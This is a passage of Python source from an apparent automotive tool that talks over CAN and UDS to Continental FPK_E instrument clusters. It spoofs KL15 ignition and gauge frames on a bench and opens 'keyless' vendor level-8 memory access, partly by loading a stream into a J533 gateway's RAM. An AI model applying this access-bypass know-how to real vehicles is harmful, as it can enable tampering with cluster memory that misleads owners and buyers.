        self._keepalive_thread: threading.Thread | None = None
        self._keepalive_started_at: float | None = None
        self._drive_stop: threading.Event | None = None
        self._drive_thread: threading.Thread | None = None
        self.sim_speed_kmh: float = 0.0
        self.sim_rpm: float = 800.0
        self.sim_temp_c: float = 90.0
        self.sim_auto_sweep: bool = True
        self._saved_coil_key_flags: tuple[int | None, int] | None = None
        # Set behind a J533 bridge driven by a slow adapter: sends the level-8 stream from the gateway itself, which
        # holds the stream built for `gateway_burst_profile`
        self.gateway_burst: Any = None
        self.gateway_burst_profile: str | None = None

        if bus is None:
            close_active_fpke_link()

        try:
            self.attach_log(log_path)

            if bus is not None:
                self.bus = bus
                self._owns_bus = False
            elif interface == "dpdu":
                from contitool.can import dpdu

                self._borrowed = dpdu.open_session(port or "", bitrate)
                self.bus = self._borrowed
                self._owns_bus = False
            elif interface == "j2534":
                from contitool.can.j2534 import J2534Bus

                self.bus = J2534Bus(port, bitrate)
                self._owns_bus = True
            elif interface == "canhacker":
                from contitool.can.canhacker import CanHackerBus

                self.bus = CanHackerBus(port or "", bitrate)
                self._owns_bus = True
            else:
                kwargs: dict[str, Any] = {
                    "interface": interface,
                    "channel": port,
                    "bitrate": bitrate,
                    "timeout": 0.1,
                }
                if interface == "slcan":
                    kwargs["tty_baudrate"] = tty_baudrate
                from contitool.can.transport import _validate_and_open_can_bus

                self.bus = _validate_and_open_can_bus(kwargs)
                if interface == "slcan":
                    _tune_slcan_bus(self.bus)
                self._owns_bus = True
            self._timer_held = _acquire_win_timer()
        except BaseException:
            self.close()
            raise

    @property
    def sw_profile(self) -> str | None:
        return self._sw_profile

    @sw_profile.setter
    def sw_profile(self, value: str | None) -> None:
        norm = value.strip().lower() if isinstance(value, str) and value.strip() else None
        if self._sw_profile != norm:
            self._resolved_saved_return = None
        self._sw_profile = norm

    def attach_log(self, log_path: Path | None) -> None:
        with self._log_lock:
            if self._log_file is not None:
                with contextlib.suppress(Exception):
                    self._log_file.close()
                self._log_file = None
            if log_path is not None:
                log_path.parent.mkdir(parents=True, exist_ok=True)
                self._log_file = log_path.open("a", encoding="utf-8", buffering=1)

    def close(self) -> None:
        self.is_closed = True
        self.level8_active = False
        self._stack_profile_verified = False
        self._resolved_saved_return = None
        self._saved_coil_key_flags = None
        self.stop_drive_simulation()
        self.stop_keepalive()
        if getattr(self, "_timer_held", False):
            _release_win_timer()
            self._timer_held = False
        if getattr(self, "_owns_bus", False) and getattr(self, "bus", None) is not None:
            with contextlib.suppress(Exception):
                self.bus.shutdown()
            self._owns_bus = False
        if getattr(self, "_borrowed", None) is not None:
            from contitool.can import dpdu

            dpdu.release_session(self._borrowed)
            self._borrowed = None
        with self._log_lock:
            if self._log_file is not None:
                with contextlib.suppress(Exception):
                    self._log_file.close()
                self._log_file = None

    def __enter__(self) -> FpkeCanLink:
        return self

    def __exit__(self, exc_type: Any, exc: Any, tb: Any) -> None:
        self.close()

    def _record_frame(self, direction: str, arb_id: int, extended: bool, data: bytes) -> None:
        rel_t = time.monotonic() - self._t0
        if not (direction == "rx" and self._rx_trace_suspended):
            with self._history_lock:
                self._history.append((rel_t, direction, arb_id, extended, data))
            with self._log_lock:
                if self._log_file is not None:
                    self._log_file.write(
                        json.dumps(
                            {
                                "time": time.time(),
                                "direction": direction,
                                "id": f"0x{arb_id:08X}" if extended else f"0x{arb_id:03X}",
                                "extended": extended,
                                "dlc": len(data),
                                "data": data.hex(),
                            }
                        )
                        + "\n"
                    )

    @contextlib.contextmanager
    def suspend_rx_trace(self) -> Iterator[None]:
        self._rx_trace_suspended += 1
        try:
            yield
        finally:
            self._rx_trace_suspended -= 1

    def write_stream_summary(self, address: int, expected: int, received: int, frames: int) -> None:
        with self._log_lock:
            if self._log_file is not None:
                self._log_file.write(
                    json.dumps(
                        {
                            "time": time.time(),
                            "direction": "rx_stream",
                            "id": f"0x{self.STREAM_RX_ID:03X}",
                            "address": f"0x{address:08X}",
                            "expected_bytes": expected,
                            "received_bytes": received,
                            "frames": frames,
                        }
                    )
                    + "\n"
                )

    def save_can_log(self, path: Path) -> None:
        """Save TX/RX frame history in the `audi-83a-keyless-can-access.md` `.can.log` text format."""
        with self._history_lock:
            history = list(self._history)
        lines = [
            f"{ts:.6f} {direction} {can_id:08X} {int(extended)} {len(data)} {data.hex()}"
            for ts, direction, can_id, extended, data in history
        ]
        atomic_write(path, ("\n".join(lines) + ("\n" if lines else "")).encode("utf-8"))

    # ── Keepalive background thread (0x3C0, 0x663, 0x585, 0x3BE) & bench controls ──

    def is_keepalive_running(self) -> bool:
        return self._keepalive_thread is not None and self._keepalive_thread.is_alive()

    def send_kl15_frame(self, *, kl15: bool = True) -> None:
        """Send one `0x3C0 Klemmen_Status_01` frame with valid `CRC8H2F` and a shared rolling counter."""
        with self._kl15_lock:
            cnt = self._kl15_cnt
            self._kl15_cnt = (cnt + 1) & 0x0F
        self.send_frame(0x3C0, build_fpke_drive_frame(0x3C0, cnt, kl15=kl15), extended=False)

    def start_keepalive(self) -> None:
        if self.via_gateway or self.is_keepalive_running():
            return
        stop = threading.Event()
        self._keepalive_stop = stop
        if self._keepalive_started_at is None:
            self._keepalive_started_at = time.monotonic()

        def _loop() -> None:
            tick = 0
            while not stop.is_set():
                if getattr(self.bus, "spent", False):
                    break
                if tick % 2 == 0:
                    with contextlib.suppress(Exception):
                        self.send_frame(FPKE_NM_WAKE_ID, FPKE_NM_WAKE_DATA, extended=True)
                    if stop.wait(0.002):
                        break
                for can_id, payload in FPKE_KEEPALIVE_PATTERN:
                    if stop.is_set() or getattr(self.bus, "spent", False):
                        break
                    if self.is_drive_simulation_running() and can_id in (0x3C0, 0x3BE):
                        continue
                    with contextlib.suppress(Exception):
                        if can_id == 0x3C0:
                            self.send_kl15_frame(kl15=True)
                        else:
                            self.send_frame(can_id, payload, extended=False)
                    if stop.wait(0.002):
                        break
                tick += 1
                stop.wait(0.19)

        t = threading.Thread(target=_loop, name="fpke-keepalive", daemon=True)
        self._keepalive_thread = t
        t.start()

    def stop_keepalive(self) -> None:
        if self._keepalive_stop is not None:
            self._keepalive_stop.set()
        if self._keepalive_thread is not None:
            self._keepalive_thread.join(timeout=1.0)
        self._keepalive_stop = None
        self._keepalive_thread = None
        self._keepalive_started_at = None

    def set_kl15(self, enabled: bool) -> None:
        """Enable or disable periodic KL15 ignition broadcast (`0x3C0` + `0x663` + `0x585` + `0x3BE`)."""
        if self.via_gateway:
            raise RuntimeError(
                tr(
                    "Стендовая эмуляция зажигания KL15 (Komfort CAN) запрещена в режиме подключения через шлюз J533 (OBD).",
                    "Bench Komfort CAN KL15 ignition spoofing is not allowed when connected via J533 gateway (OBD).",
                )
            )
        if enabled:
            self.start_keepalive()
            with contextlib.suppress(Exception):
                self.send_frame(FPKE_NM_WAKE_ID, FPKE_NM_WAKE_DATA, extended=True)
                self.send_kl15_frame(kl15=True)
                self.send_frame(0x663, bytes.fromhex("0000000e00000000"), extended=False)
        else:
            self.stop_drive_simulation()
            self.stop_keepalive()
            for _ in range(3):
                with contextlib.suppress(Exception):
                    self.send_kl15_frame(kl15=False)
                time.sleep(0.02)

    def send_mfl_button(self, code: int, event: int = 1, hold_s: float = 0.2) -> None:
        """Send a steering-wheel button press on `0x5BF` (`MFL_Tasten_Kon_01`) with `0x663` group-5 master supervision."""
        self.send_frame(0x663, bytes.fromhex("0000000e00000000"), extended=False)
        self.send_frame(0x5BF, bytes([code & 0xFF, 0x00, event & 0xFF, 0x00]), extended=False)
        if hold_s > 0:
            time.sleep(hold_s)
        self.send_frame(0x5BF, b"\x00\x00\x00\x00", extended=False)

    def is_drive_simulation_running(self) -> bool:
        return self._drive_thread is not None and self._drive_thread.is_alive()

    def set_drive_targets(
        self,
        *,
        speed_kmh: float | None = None,
        rpm: float | None = None,
        temp_c: float | None = None,
        auto_sweep: bool | None = None,
    ) -> None:
        if speed_kmh is not None:
            self.sim_speed_kmh = max(0.0, min(260.0, float(speed_kmh)))
        if rpm is not None:
            self.sim_rpm = max(0.0, min(7000.0, float(rpm)))
        if temp_c is not None:
            self.sim_temp_c = max(0.0, min(130.0, float(temp_c)))
        if auto_sweep is not None:
            self.sim_auto_sweep = bool(auto_sweep)

    def start_drive_simulation(self, *, auto_sweep: bool | None = None) -> None:
        """Start background gauge signal generator (`0x31B`, `0x107`, `0x640`, `0x647`, `0x040`) with E2E CRC8H2F."""
        if self.via_gateway:
            raise RuntimeError(
                tr(
                    "Стендовая симуляция движения и стрелок (Komfort CAN) запрещена в режиме подключения через шлюз J533 (OBD).",
                    "Bench Komfort CAN drive/gauge simulation is not allowed when connected via J533 gateway (OBD).",
                )
            )
        if auto_sweep is not None:
            self.sim_auto_sweep = bool(auto_sweep)
        if self.is_drive_simulation_running():
            return
        self.start_keepalive()
        stop = threading.Event()
        self._drive_stop = stop

        def _drive_loop() -> None:
            t0 = time.monotonic()
            tick = 0
            dist_m = 0.0
            prev_t = t0
            cnt: dict[int, int] = {cid: 0 for cid in (0x3C0, 0x31B, 0x0FD, 0x107, 0x3BE, 0x640, 0x647, 0x040, 0x65D)}
            while not stop.is_set():
                now = time.monotonic()
                dt = max(0.0, now - prev_t)
                prev_t = now
                if self.sim_auto_sweep:
                    phase = (now - t0) % 16.0
                    if phase < 6.0:
                        frac = phase / 6.0
                        spd = 120.0 * frac
                        rpm = 800.0 + 2700.0 * frac
                    elif phase < 10.0:
                        spd = 120.0
                        rpm = 3500.0
                    else:
                        frac = max(0.0, 1.0 - (phase - 10.0) / 6.0)
                        spd = 120.0 * frac
                        rpm = 800.0 + 2700.0 * frac
                    self.sim_speed_kmh = spd
                    self.sim_rpm = rpm
                else:
                    spd = self.sim_speed_kmh
                    rpm = self.sim_rpm
                dist_m += (spd / 3.6) * dt

                # 20 ms grid: 0x0FD & 0x107 every 20 ms; 0x31B & 0x040 every 40 ms; 0x3C0/0x3BE/0x640/0x647/0x65D every 100 ms
                due = [0x0FD, 0x107]
                if tick % 2 == 0:
                    due.extend([0x31B, 0x040])
                if tick % 5 == 0:
                    due.extend([0x3C0, 0x3BE, 0x640, 0x647, 0x65D])
                for cid in due:
                    if stop.is_set():
                        break
                    c = cnt[cid]
                    cnt[cid] = (c + 1) & 0x0F
                    frame = build_fpke_drive_frame(
                        cid,
                        c,
                        speed_kmh=spd,
                        rpm=rpm,
                        temp_c=self.sim_temp_c,
                        distance_m=dist_m,
                        kl15=True,
                    )
                    with contextlib.suppress(Exception):
                        self.send_frame(cid, frame, extended=False)
                tick += 1
                stop.wait(0.02)

        t = threading.Thread(target=_drive_loop, name="fpke-drive-sim", daemon=True)
        self._drive_thread = t
        t.start()

    def stop_drive_simulation(self) -> None:
        if self._drive_stop is not None:
            self._drive_stop.set()
        if self._drive_thread is not None:
            self._drive_thread.join(timeout=1.0)
        self._drive_stop = None
        self._drive_thread = None

    @contextlib.contextmanager
    def paused_keepalive(self) -> Iterator[None]:
        """Temporarily pause keepalive and drive simulation during time-critical bursts (`0x1BFCA2ED` or `0x6F1` streaming)."""
        was_ka = self.is_keepalive_running()
        was_drv = self.is_drive_simulation_running()
        if was_drv:
            self.stop_drive_simulation()
        if was_ka:
            self.stop_keepalive()
        try:
            yield
        finally:
            if was_ka:
                self.start_keepalive()
            if was_drv:
                self.start_drive_simulation()

    # ── Frame & ISO-TP I/O ──

    def drain_rx(self, max_frames: int = 128, *, quick: bool = False) -> int:
        slcan_port = getattr(self.bus, "serialPortOrig", None)
        port = slcan_port if quick else None
        parsed = getattr(self.bus, "_queue", None)
        raw_buf = getattr(self.bus, "_buffer", None)
        drained = 0
        polls = 0
        max_polls = max_frames * 4 + 128
        while drained < max_frames and polls < max_polls:
            polls += 1
            has_buf_line = isinstance(raw_buf, bytearray) and (13 in raw_buf or 7 in raw_buf)
            if (
                port is not None
                and callable(getattr(port, "in_waiting", None)) is False
                and not getattr(port, "in_waiting", 0)
                and not (parsed and parsed.qsize())
                and not has_buf_line
            ):
                break
            msg = self.bus.recv(timeout=0.0)
            if msg is None:
                still_queued = (
                    (isinstance(raw_buf, bytearray) and (13 in raw_buf or 7 in raw_buf))
                    or bool(parsed and parsed.qsize())
                    or bool(slcan_port is not None and getattr(slcan_port, "in_waiting", 0))
                )
                if still_queued:
                    continue
                break
            raw = bytes(msg.data)
            self.rx_frames += 1
            drained += 1
            if drained <= 32:
                self._record_frame("rx", msg.arbitration_id, bool(msg.is_extended_id), raw)
        return drained

    def send_frame(
        self,
        identifier: int,
        data: bytes | bytearray,
        *,
        extended: bool = False,
        pad: int | None = None,
    ) -> None:
        raw = bytes(data)
        if pad is not None and len(raw) < 8:
            raw += bytes([pad]) * (8 - len(raw))
        msg = can.Message(arbitration_id=identifier, data=raw, is_extended_id=extended)
        with self._tx_lock:
            self.bus.send(msg, timeout=FRAME_SEND_TIMEOUT)
            self.tx_frames += 1
        self._record_frame("tx", identifier, extended, raw)

    def receive_frame(
        self,
        identifier: int | None = None,
        *,
        extended: bool | None = None,
        timeout: float = 2.0,
    ) -> Any:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            wait = min(0.05, max(0.002, deadline - time.monotonic()))
            msg = self.bus.recv(timeout=wait)
            if msg is None:
                continue
            raw = bytes(msg.data)
            is_ext = bool(msg.is_extended_id)
            self.rx_frames += 1
            self._record_frame("rx", msg.arbitration_id, is_ext, raw)
            if identifier is not None and msg.arbitration_id != identifier:
                continue
            if extended is not None and is_ext != extended:
                continue
            return msg
        target = f"0x{identifier:X}" if identifier is not None else "any ID"
        raise TimeoutError(f"No CAN frame from {target} within {timeout:.1f}s")

    def receive_flow_control(self, timeout: float = 2.0) -> tuple[int, int]:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            msg = self.receive_frame(self.UDS_RX_ID, extended=False, timeout=max(0.05, deadline - time.monotonic()))
            if not msg.data:
                continue
            pci_type = msg.data[0] >> 4
            fc_status = msg.data[0] & 0x0F
            if pci_type == 3:
                if fc_status == 0:
                    bs = msg.data[1] if len(msg.data) > 1 else 0
                    st_min = msg.data[2] if len(msg.data) > 2 else 0
                    return bs, st_min
                if fc_status == 1:
                    continue
                raise RuntimeError(f"ISO-TP FlowControl Overflow/Abort from 0x{self.UDS_RX_ID:03X}: {bytes(msg.data).hex()}")
        raise TimeoutError(f"Timed out waiting for ISO-TP FlowControl from 0x{self.UDS_RX_ID:03X}")

    @staticmethod
    def _st_min_seconds(st_min: int) -> float:
        if 0x01 <= st_min <= 0x7F:
            return st_min / 1000.0
        if 0xF1 <= st_min <= 0xF9:
            return (st_min - 0xF0) / 10_000.0
        return 0.0

    def send_uds(self, uds_payload: bytes) -> None:
        """Send 11-bit UDS payload on `0x714` using SingleFrame or MultiFrame with `FlowControl` from `0x77E`."""
        payload = bytes(uds_payload)
        if not payload:
            raise ValueError("Empty UDS payload")
        length = len(payload)
        if length > 4095:
            raise ValueError(f"UDS payload too large for ISO-TP ({length} > 4095 B)")
        if length <= 7:
            self.send_frame(self.UDS_TX_ID, bytes([length]) + payload, extended=False, pad=0xAA)
            return
        self.send_frame(
            self.UDS_TX_ID,
            bytes([0x10 | ((length >> 8) & 0x0F), length & 0xFF]) + payload[:6],
            extended=False,
        )
        block_size, st_min = self.receive_flow_control()
        seq = 1
        offset = 6
        sent = 0
        delay = self._st_min_seconds(st_min)
        while offset < length:
            if delay == 0 and hasattr(self.bus, "send_batch"):
                limit = (block_size - (sent % block_size)) if block_size else ((length - offset + 6) // 7)
                batch: list[Any] = []
                while offset < length and len(batch) < limit:
                    chunk = payload[offset : offset + 7]
                    raw = bytes([0x20 | seq]) + chunk
                    if len(raw) < 8:
                        raw += b"\xaa" * (8 - len(raw))
                    msg = can.Message(arbitration_id=self.UDS_TX_ID, data=raw, is_extended_id=False)
                    self._record_frame("tx", self.UDS_TX_ID, False, raw)
                    batch.append(msg)
                    seq = (seq + 1) & 0x0F
                    offset += len(chunk)
                    sent += 1
                with self._tx_lock:
                    self.bus.send_batch(batch, timeout=BLOCK_SEND_TIMEOUT)
                    self.tx_frames += len(batch)
            else:
                chunk = payload[offset : offset + 7]
                self.send_frame(self.UDS_TX_ID, bytes([0x20 | seq]) + chunk, extended=False, pad=0xAA)
                seq = (seq + 1) & 0x0F
                offset += len(chunk)
                sent += 1
                if delay > 0 and offset < length:
                    time.sleep(delay)
            if block_size and sent % block_size == 0 and offset < length:
                block_size, st_min = self.receive_flow_control()
                delay = self._st_min_seconds(st_min)

    def receive_uds(self, timeout: float = 2.0) -> bytes:
        """Receive 11-bit UDS response on `0x77E` with strict sequence number and length validation."""
        deadline = time.monotonic() + timeout
        while True:
            rem = deadline - time.monotonic()
            if rem <= 0:
                raise TimeoutError(f"UDS response timeout ({timeout:.1f}s) on 0x{self.UDS_RX_ID:03X}")
            first = self.receive_frame(self.UDS_RX_ID, extended=False, timeout=rem)
            raw0 = bytes(first.data)
            if not raw0:
                continue
            kind = raw0[0] >> 4
            if kind == 0:
                sf_len = raw0[0] & 0x0F
                if sf_len == 0 or 1 + sf_len > len(raw0):
                    continue
                return raw0[1 : 1 + sf_len]
            if kind == 1:
                total = ((raw0[0] & 0x0F) << 8) | raw0[1]
                output = bytearray(raw0[2:])
                seq = 1
                self.send_frame(self.UDS_TX_ID, b"\x30\x00\x00", extended=False, pad=0xAA)
                while len(output) < total:
                    rem_cf = deadline - time.monotonic()
                    if rem_cf <= 0:
                        raise TimeoutError(
                            f"ISO-TP ConsecutiveFrame timeout on 0x{self.UDS_RX_ID:03X} ({len(output)}/{total} B)"
                        )
                    msg = self.receive_frame(self.UDS_RX_ID, extended=False, timeout=rem_cf)
                    cf = bytes(msg.data)
                    if not cf or (cf[0] >> 4) != 2:
                        raise RuntimeError(f"Expected ISO-TP ConsecutiveFrame on 0x{self.UDS_RX_ID:03X}, got: {cf.hex()}")
                    if (cf[0] & 0x0F) != (seq & 0x0F):
                        raise RuntimeError(
                            f"ISO-TP sequence error on 0x{self.UDS_RX_ID:03X}: expected {seq & 0x0F:X}, got {cf.hex()}"
                        )
                    output.extend(cf[1:])
                    seq += 1
                return bytes(output[:total])

    @contextlib.contextmanager
    def uds_session(self) -> Iterator[bool]:
        """Use hardware ISO-TP (D-PDU ISO_15765 / J2534 ISO15765) when routing UDS through a gateway."""
        if self._hw_uds:
            yield True
            return
        bus_ctx = getattr(self.bus, "uds_session", None)
        if not (self.via_gateway or self.ecu_kind == "kombi") or not callable(bus_ctx):
            yield False
            return
        with bus_ctx(self.UDS_TX_ID, self.UDS_RX_ID) as active:
            self._hw_uds = bool(active)
            try:
                yield self._hw_uds
            finally:
                self._hw_uds = False

    def _needs_hw_uds(self) -> bool:
        if self._hw_uds:
            return True
        if not (self.via_gateway or self.ecu_kind == "kombi"):
            return False
        if getattr(self.bus, "uds_only", False):
            return True
        nonraw = getattr(self.bus, "nonraw", None)
        return bool(nonraw) and self.UDS_TX_ID not in nonraw

    def request_uds(
        self,
        uds_payload: bytes,
        expected_sid: int | None = None,
        *,
        timeout: float = 2.0,
        allow_pending: bool = True,
    ) -> bytes:
        """Send UDS request on `0x714` and return validated response from `0x77E`, waiting through NRC `0x78`."""
        req = bytes(uds_payload)
        if not req:
            raise ValueError("Empty UDS payload")
        req_sid = req[0]
        if expected_sid is None:
            expected_sid = (req_sid + 0x40) & 0xFF
        if self._needs_hw_uds():
            with self.uds_session() as active:
                if not active:
                    raise TimeoutError(f"UDS response timeout ({timeout:.1f}s) for {req[:8].hex()}")
                resp = self.bus.request_uds(req, timeout=timeout, allow_pending=allow_pending)
                return _checked_response(req_sid, resp, expected_sid, req=req)
        self.drain_rx(quick=True)
        self.send_uds(req)
        want = positive_prefix(req) if expected_sid == ((req_sid + 0x40) & 0xFF) else bytes([expected_sid])
        deadline = time.monotonic() + timeout
        wait = max(timeout, 2.5)
        while True:
            rem = deadline - time.monotonic()
            if rem <= 0:
                raise TimeoutError(f"UDS response timeout ({timeout:.1f}s) for {req[:8].hex()}")
            resp = self.receive_uds(timeout=min(wait, rem))
            if not resp:
                continue
            if resp[0] == 0x7F:
                if len(resp) >= 2 and resp[1] != req_sid:
                    continue
                if allow_pending and len(resp) >= 3 and resp[1] == req_sid and resp[2] == 0x78:
                    deadline = max(deadline, time.monotonic() + P2_STAR_WAIT)
                    wait = P2_STAR_WAIT
                    continue
                return _checked_response(req_sid, resp, expected_sid, req=req)
            if not resp.startswith(want):
                continue
            return _checked_response(req_sid, resp, expected_sid, req=req)


# ────────────────────────────── Active Session Registry ──────────────────────────────

_ACTIVE_LINK_LOCK = threading.Lock()
_ACTIVE_LINK: FpkeCanLink | None = None


def get_active_fpke_link(
    port: str | None = None,
    interface: str | None = None,
    *,
    ecu_kind: str | None = None,
) -> FpkeCanLink | None:
    """Return the currently open `FpkeCanLink` if it is alive (and matches `port`/`interface`/`ecu_kind` when specified)."""
    with _ACTIVE_LINK_LOCK:
        link = _ACTIVE_LINK
        if link is None or link.is_closed:
            return None
        if port is not None and link.port != port:
            return None
        if interface is not None and link.interface != interface:
            return None
        if ecu_kind is not None and getattr(link, "ecu_kind", "fpke") != ecu_kind:
            return None
        return link


def set_active_fpke_link(link: FpkeCanLink | None) -> None:
    """Register `link` as the active persistent FPK_E CAN session link, closing any previous link."""
    global _ACTIVE_LINK
    with _ACTIVE_LINK_LOCK:
        old = _ACTIVE_LINK
        _ACTIVE_LINK = link
    if old is not None and old is not link and not old.is_closed:
        old.close()


def close_active_fpke_link() -> None:
    """Close and clear the active persistent FPK_E CAN session link."""
    set_active_fpke_link(None)


def open_or_reuse_fpke_link(
    port: str,
    *,
    interface: str = "slcan",
    log_path: Path | None = None,
    bus: Any | None = None,
    via_gateway: bool = False,
    ecu_kind: str = "fpke",
) -> FpkeCanLink:
    """Reuse the open `FpkeCanLink` for `(port, interface, via_gateway, ecu_kind)` if available, or open a new persistent link."""
    global _ACTIVE_LINK
    with _ACTIVE_LINK_LOCK:
        cur = _ACTIVE_LINK
        if (
            cur is not None
            and not cur.is_closed
            and cur.port == port
            and cur.interface == interface
            and cur.via_gateway == bool(via_gateway)
            and getattr(cur, "ecu_kind", "fpke") == ecu_kind
            and (bus is None or cur.bus is bus)
        ):
            if log_path is not None:
                cur.attach_log(log_path)
            return cur
        _ACTIVE_LINK = None
    if cur is not None and not cur.is_closed:
        cur.close()
    new_link = FpkeCanLink(
        port,
        interface=interface,
        log_path=log_path,
        bus=bus,
        via_gateway=via_gateway,
        ecu_kind=ecu_kind,
    )
    superseded: FpkeCanLink | None = None
    with _ACTIVE_LINK_LOCK:
        superseded = _ACTIVE_LINK
        _ACTIVE_LINK = new_link
    if superseded is not None and superseded is not new_link and not superseded.is_closed:
        with contextlib.suppress(Exception):
            superseded.close()
    return new_link


@contextlib.contextmanager
def _managed_fpke_link(
    port: str,
    *,
    interface: str = "slcan",
    log_path: Path | None = None,
    bus: Any | None = None,
    keep_open: bool = False,
    via_gateway: bool = False,
    ecu_kind: str = "fpke",
    sw_profile: str | None = None,
    fallback_sw_profile: str | None = None,
) -> Iterator[FpkeCanLink]:
    """Yield an `FpkeCanLink`, keeping it open on exit when `keep_open=True` or when reusing an active session."""
    norm_sw = fpke_get_profile(sw_profile)["name"] if sw_profile else None
    norm_fb = (
        fallback_sw_profile.strip().lower()
        if (fallback_sw_profile and fallback_sw_profile.strip().lower() in FPKE_PROFILES)
        else None
    )
    active = get_active_fpke_link(port, interface, ecu_kind=ecu_kind)
    reused = (
        active is not None
        and active.via_gateway == bool(via_gateway)
        and (bus is None or getattr(active, "bus", None) is bus)
    )
    if keep_open or reused:
        lnk = open_or_reuse_fpke_link(
            port,
            interface=interface,
            log_path=log_path,
            bus=bus,
            via_gateway=via_gateway,
            ecu_kind=ecu_kind,
        )
        if norm_sw is not None:
            lnk._explicit_sw_profile = norm_sw
            lnk.sw_profile = norm_sw
            lnk._stack_profile_verified = False
            lnk._resolved_saved_return = None
        if norm_fb is not None:
            lnk._fallback_sw_profile = norm_fb
        yield lnk
    else:
        with FpkeCanLink(
            port,
            interface=interface,
            log_path=log_path,
            bus=bus,
            via_gateway=via_gateway,
            ecu_kind=ecu_kind,
            sw_profile=norm_sw,
        ) as link:
            link._fallback_sw_profile = norm_fb
            yield link


@contextlib.contextmanager
def _managed_fpke_session(
    port: str,
    *,
    interface: str = "slcan",
    log_path: Path | None = None,
    bus: Any | None = None,
    keep_open: bool = False,
    via_gateway: bool = False,
    gateway_bridge: bool = False,
    gateway_channel: int = 0,
    needs_level8: bool = True,
    sw_profile: str | None = None,
    fallback_sw_profile: str | None = None,
    reporter: OperationReporter = NULL_REPORTER,
) -> Iterator[tuple[FpkeCanLink, bool]]:
    """Open an FPK_E CAN session over either direct CAN or a J533 gateway (with automatic Level-2 RAM-Bridge).

    Yields `(link, bridged)`:
      - `via_gateway=False`: behaves identically to `_managed_fpke_link` (`bridged=False`).
      - `via_gateway=True, needs_level8=False`: pure UDS `0x714/0x77E` through the gateway (`bridged=False`).
      - `via_gateway=True, needs_level8=True`: first checks if vendor level 8 is already open over normal UDS
        through the gateway; if so, runs directly over UDS without disrupting the gateway (`bridged=False`).
        Otherwise, enters `J533CanBridge` (`ch3 Diag CAN ↔ ch{gateway_channel}`) so 29-bit `0x1BFCA2xx`/`0x17FA0E14`
        pass transparently, runs the operation, and resets J533 cleanly back to Application on exit (`bridged=True`).
    """
    norm_sw = fpke_get_profile(sw_profile)["name"] if sw_profile else None
    norm_fb = (
        fallback_sw_profile.strip().lower()
        if (fallback_sw_profile and fallback_sw_profile.strip().lower() in FPKE_PROFILES)
        else None
    )
    if not via_gateway:
        with _managed_fpke_link(
            port,
            interface=interface,
            log_path=log_path,
            bus=bus,
            keep_open=keep_open,
            via_gateway=False,
            sw_profile=norm_sw,
            fallback_sw_profile=norm_fb,
        ) as link:
            yield link, False
        return

    if not needs_level8:
        with _managed_fpke_link(
            port,
            interface=interface,
            log_path=log_path,
            bus=bus,
            keep_open=keep_open,
            via_gateway=True,
            sw_profile=norm_sw,
            fallback_sw_profile=norm_fb,
        ) as link:
            yield link, False
        return

    # Probe whether vendor level 8 is already active over normal J533 UDS before disrupting the gateway
    close_active_fpke_link()
    gateway_sends_stream = gateway_bridge and bus is None and interface not in FPKE_NATIVE_INTERFACES
    burst_profile: str | None = None
    probe = FpkeCanLink(port, interface=interface, log_path=log_path, bus=bus, via_gateway=True, sw_profile=norm_sw)
    probe._fallback_sw_profile = norm_fb
    try:
        already_l8 = False
        try:
            already_l8 = fpke_check_level8(probe, timeout=0.6) is not None
        except Exception:
            already_l8 = False
        if already_l8:
            reporter.info(
                tr(
                    "Уровень доступа 8 уже открыт — работаем напрямую по UDS через шлюз J533 без запуска моста.",
                    "Vendor level 8 is already active — running directly over J533 UDS without starting the bridge.",
                )
            )
            yield probe, False
            return

        # A VAS 6154 sends one frame per 3-7 ms, too slow for the level-8 stream: the gateway sends it instead, so the
        # table (which depends on the firmware profile) goes into its RAM with the bridge applet. When live DIDs are
        # wiped on a corrupted cluster, fall back to an explicit or backup-inferred profile.
        burst_profile = (norm_sw or _read_sw_profile(probe) or norm_fb) if gateway_sends_stream else None
        sup_pre = _check_fpke_link_support(probe, reporter=reporter)
        if sup_pre.get("non_continental"):
            raise RuntimeError(
                str(
                    sup_pre.get("warning")
                    or tr(
                        "Подключена приборная панель стороннего производителя (Bosch / Magneti Marelli / Visteon / JCI). "
                        "Модуль FPK_E поддерживает только приборные панели Continental RH850.",
                        "Connected instrument cluster is not a Continental unit (Bosch / Magneti Marelli / Visteon / JCI). "
                        "The FPK_E module only supports Continental RH850 instrument clusters.",
                    )
                )
            )
    finally:
        if not probe.level8_active:
            probe.close()
    if gateway_sends_stream and burst_profile is None:
        raise RuntimeError(
            tr(
                "Панель приборов не сообщила версию ПО (нет ответа на UDS 22 F189 / F187), а без неё шлюзу J533 "
                "нельзя загрузить поток уровня 8. Выберите бэкап DataFlash для восстановления (или укажите профиль ПО) "
                "либо включите зажигание (KL15) и повторите.",
                "The instrument cluster did not report its software version (no answer to UDS 22 F189 / F187), "
                "and the J533 gateway cannot be given the level-8 stream without it. Select a DataFlash backup "
                "to restore (or specify the SW profile), or switch ignition (KL15) on and retry.",
            )
        )
    if not gateway_bridge:
        raise RuntimeError(
            tr(
                "Для доступа уровня 8 к памяти панели приборов FPK_E через шлюз требуется шлюз "
                "Continental 3Q0 907 530 и адаптер с произвольным raw CAN (CANable / SLCAN / candleLight или "
                "VNCI, принимающий в RawMode все идентификаторы) для запуска прозрачного RAM-моста — либо прямое "
                "подключение к CAN панели приборов (T18).",
                "Keyless level-8 access to an FPK_E instrument cluster through a gateway requires a Continental "
                "3Q0 907 530 gateway and an adapter with arbitrary raw CAN (CANable / SLCAN / candleLight, or a "
                "VNCI whose RawMode receives every identifier) for the transparent RAM bridge — or a direct "
                "connection to the cluster CAN bus (T18).",
            )
        )

    from contitool.can.bridge import j533_can_bridge

    fpke_rx_filter = (
        (FPKE_UDS_RX_ID, False),
        (FPKE_STREAM_RX_ID, False),
        (FPKE_ARM_RESPONSE_ID, True),
        (FPKE_CF_CH9_ID, True),
    )
    with j533_can_bridge(
        port,
        interface=interface,
        target_channel=gateway_channel,
        log_path=None,
        bus=bus,
        burst_frames=fpke_level8_frames(burst_profile) if burst_profile else None,
        target_rx_filter=fpke_rx_filter,
        reporter=reporter,
    ) as bridge:
        with FpkeCanLink(
            port,
            interface=interface,
            log_path=log_path,
            bus=bridge.bus,
            via_gateway=False,
            sw_profile=norm_sw or burst_profile,
        ) as br_link:
            br_link._explicit_sw_profile = norm_sw
            br_link._fallback_sw_profile = norm_fb
            if burst_profile:
                br_link.gateway_burst = bridge.fire_burst
                br_link.gateway_burst_profile = burst_profile
            yield br_link, True


def can_fpke_run_level8_action(
    port: str,
    action: Any,
    *,
